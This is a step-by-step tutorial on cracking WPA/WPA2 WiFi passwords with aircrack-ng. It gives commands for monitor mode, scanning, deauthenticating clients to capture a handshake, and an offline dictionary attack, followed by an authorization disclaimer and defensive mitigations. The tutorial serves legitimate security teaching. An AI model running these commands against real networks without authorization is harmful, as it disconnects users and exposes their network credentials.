# WiFi Password Cracking (WPA Handshake Capture & Dictionary Attack)

## Overview

**Goal:** Capture the WPA/WPA2 four-way handshake of a target wireless network and attempt to recover its password using an offline dictionary attack, with the `aircrack-ng` suite.

## Prerequisites

- A **USB WiFi adapter that supports monitor mode and packet injection**. Most built-in laptop WiFi cards do not support this. Chipsets such as Atheros or Ralink are commonly known to work well.
- The adapter **must operate on the same GHz band** (2.4 GHz / 5 GHz) as the target network — this includes the target network itself.
- The `aircrack-ng` suite installed (`airmon-ng`, `airodump-ng`, `aireplay-ng`, `aircrack-ng`).
- Perform this only on a network you own or have explicit, written authorization to test.

## Tools Used

| Tool | Purpose |
|---|---|
| `ifconfig` / `iwconfig` | View and verify network interfaces and their current mode |
| `airmon-ng` | Enables monitor mode on the wireless adapter |
| `airodump-ng` | Captures nearby WiFi traffic and displays network/client info |
| `aireplay-ng` | Sends deauthentication frames to force a handshake |
| `aircrack-ng` | Runs a dictionary attack against a captured handshake |

## Step-by-Step Process

**1. Identify the wireless interface**
```bash
ifconfig
```
Lists network interfaces and shows the wireless card, typically starting with `wlan0`.

**2. Check the interface's current mode**
```bash
iwconfig
```
Shows `wlan0`'s current mode (normally `Managed`) and other wireless details.

**3. Enable monitor mode**
```bash
airmon-ng start wlan0
```
Switches `wlan0` from Managed mode into **Monitor mode**, creating a new interface, `wlan0mon`. Monitor mode is what allows the adapter to passively capture all wireless frames in range — not just ones addressed to your own device. Note: enabling monitor mode only lets you gather information about surrounding networks; it does not by itself initiate any connection.

**4. Scan surrounding networks**
```bash
airodump-ng wlan0mon
```
Shows every wireless network in range along with key details:

| Field | Meaning |
|---|---|
| `ESSID` | Network name |
| `BSSID` | MAC address of the access point |
| `PWR` | Signal strength — the closer to 0, the closer you are to the AP |
| `CH` | Channel number |
| `ENC` | Encryption type |
| `STATION` | MAC address of a device connected to the AP |

**5. Target the specific network and start capturing**
```bash
airodump-ng --channel <CH> --bssid <TARGET_BSSID> --write result wlan0mon
```
Narrows the capture to the target AP's channel and BSSID, and writes all captured packets to files prefixed `result` in the current directory. This is where the WPA handshake will be recorded once captured.

**6. Force a handshake via deauthentication (open a new terminal)**
```bash
aireplay-ng --deauth 5 -a <TARGET_AP_BSSID> -c <TARGET_CLIENT_BSSID> wlan0mon
```
Sends 5 deauthentication frames to a client connected to the AP, forcing it to momentarily disconnect and automatically reconnect. The reconnection is what produces the WPA handshake.

**7. Confirm the handshake was captured**
Switch back to the terminal running `airodump-ng` and watch for a `WPA handshake` message in the top-right corner, then stop the capture with `Ctrl+C`.

**8. Verify the capture file**
```bash
clear
ls
```
Confirms that `result-01.cap` (and related files) were created.

**9. Build a wordlist**
```bash
cat /usr/share/wordlists/fasttrack.txt
```
Displays the contents of a built-in candidate password list to review potential passwords.

```bash
nano wordlist.txt
```
Creates a new file and pastes in the candidate passwords copied from `fasttrack.txt` (or other sources) to build a custom wordlist. Save and exit with `Ctrl+O`, `Enter`, `Ctrl+X`.

```bash
clear
ls
```
Confirms `wordlist.txt` was created.

**10. Crack the password**
```bash
aircrack-ng result-01.cap -w wordlist.txt
```
Runs an offline dictionary attack against the captured handshake using the custom wordlist. If the correct password is present in `wordlist.txt`, `aircrack-ng` recovers it.

**11. Clean up**
```bash
airmon-ng stop wlan0mon
iwconfig
ifconfig
```
Stops monitor mode, returning the interface to normal (Managed) mode, and verifies the change with `iwconfig` / `ifconfig`.

## Important Notes

- Monitor mode only lets you gather information about surrounding networks; it does not itself start any active connection.
- A handshake can only be captured when a client (re)connects to the AP — this is why the deauthentication step is necessary.
- The USB WiFi adapter must support the same GHz band as the target network, including the target network itself.

## Mitigation / Defense

- Prefer **WPA3** where supported — its SAE handshake is resistant to this kind of offline dictionary attack.
- Use a **long, high-entropy passphrase** so a dictionary/brute-force attack is impractical.
- Enable **802.11w (Management Frame Protection)** to prevent deauthentication-based attacks.
- Monitor for abnormal deauthentication frame activity using a WIDS/WIPS solution.

## Disclaimer

This process must only be performed on networks you own or have explicit, written authorization to test. Capturing or cracking the password of a network without consent is illegal in most jurisdictions.
